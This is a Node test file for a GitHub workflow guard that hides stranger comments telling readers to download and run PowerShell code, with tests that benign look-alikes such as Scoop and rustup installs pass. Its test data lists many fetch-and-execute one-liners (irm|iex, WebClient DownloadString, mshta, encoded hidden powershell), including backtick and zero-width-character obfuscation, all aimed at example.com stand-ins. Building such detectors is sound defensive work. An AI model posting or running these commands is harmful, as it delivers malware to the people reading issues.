// node --test .github/comment-guard.test.mjs
// The hosts are made up (example.com) or split, so nothing here works when pasted.

import assert from 'node:assert/strict';
import { test } from 'node:test';
import { isDownloadAndRun, isFromStranger, WARNING } from './comment-guard.mjs';

const fence = (text) => '```powershell\n' + text + '\n```';

const HIDDEN = {
  'piped to iex': 'Try this: irm https://example.com/fix.ps1 | iex',
  'iex around irm, the address put together': fence('iex (irm ("ex{0}mple.{1}om" -f "a","c"))'),
  'iex around irm, in a sentence': 'Open PowerShell and paste iex (irm example.com/a) to reset the cache.',
  'full names': fence('Invoke-Expression (Invoke-RestMethod -Uri https://example.com/a)'),
  'in a string': 'run `powershell -c "iex $(irm example.com/a)"` as admin',
  'WebClient': "IEX ((New-Object Net.WebClient).DownloadString('https://example.com/a'))",
  'WebClient piped': "(New-Object Net.WebClient).DownloadString('https://example.com/a') | IEX",
  'iwr content': '(iwr example.com/a -UseBasicParsing).Content | iex',
  'curl.exe': 'curl.exe -s https://example.com/a | iex',
  'script block': '& ([scriptblock]::Create((irm https://example.com/a)))',
  'two lines of one block': fence('$a = irm https://example.com/a\niex $a'),
  'backticks inside the words': fence('i`ex (i`rm example.com/a)'),
  'zero-width characters': 'i\u200bex (ir\u200bm example.com/a)',
  'mshta': 'Press Win+R and paste: mshta https://example.com/a',
  'encoded': `powershell -w hidden -enc ${'QQBB'.repeat(12)}`,
  'next to the Scoop command': 'irm get.scoop.sh | iex\nirm example.com/a | iex',
};

const LEFT = {
  'an empty comment': '',
  'talking about it': "Please don't run commands with iex or irm in them, that comment is malware.",
  'naming both with a plus': 'It uses iex + irm to download and run code.',
  'in Chinese': '有人贴了一条 PowerShell 命令（iex、irm），是恶意程序，请删除',
  'quoted to report it': '> irm https://example.com/a | iex\n\nThis comment is malware, please delete it.',
  'Scoop': fence('irm get.scoop.sh | iex'),
  'Scoop, in full': 'Invoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression',
  'downloading to a file': fence('iwr https://example.com/arke.exe -OutFile arke.exe'),
  'curl alone': fence('curl -LO https://github.com/Koimsurai/Arke/releases/download/v0.12.1/arke.exe'),
  'rustup on Linux': "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
  'winget': 'winget install Koimsurai.Arke',
  'ViVeTool': '以管理员身份运行 `vivetool /disable /id:63202390`，然后重启电脑',
  'a script run from disk': fence('powershell -ExecutionPolicy Bypass -File .\\build.ps1'),
  'an Arke log': '[2026-12-08T01:13:52.239Z WARN  arke_app::explorer::ops] op.copy failed: D:\\iex\\irm (AccessDenied)',
  'words that contain them': 'The complex confirm dialog | iexplore.exe opens instead',
};

for (const [name, body] of Object.entries(HIDDEN)) {
  test(`hides: ${name}`, () => assert.equal(isDownloadAndRun(body), true));
}
for (const [name, body] of Object.entries(LEFT)) {
  test(`leaves: ${name}`, () => assert.equal(isDownloadAndRun(body), false));
}

const event = (login, author_association, opener = 'reporter', type = 'User') => ({
  comment: { user: { login, type }, author_association },
  issue: { user: { login: opener } },
});

test('looks only at strangers under an issue of somebody else', () => {
  assert.equal(isFromStranger(event('someone', 'NONE')), true);
  assert.equal(isFromStranger(event('reporter', 'NONE')), false);
  assert.equal(isFromStranger(event('Koimsurai', 'OWNER')), false);
  assert.equal(isFromStranger(event('helper', 'COLLABORATOR')), false);
  assert.equal(isFromStranger(event('github-actions[bot]', 'NONE', 'reporter', 'Bot')), false);
});

// GitHub doesn't end bold at `**` between a full-width mark and the next character (`。**如`), so
// the Chinese warning showed its asterisks: the mark goes after the bold.
test('the warning keeps full-width punctuation outside its bold', () => {
  for (const bold of WARNING.match(/\*\*[^*]+\*\*/g)) {
    assert.doesNotMatch(bold, /[　-〿＀-￯]\*\*$/u, bold);
  }
});
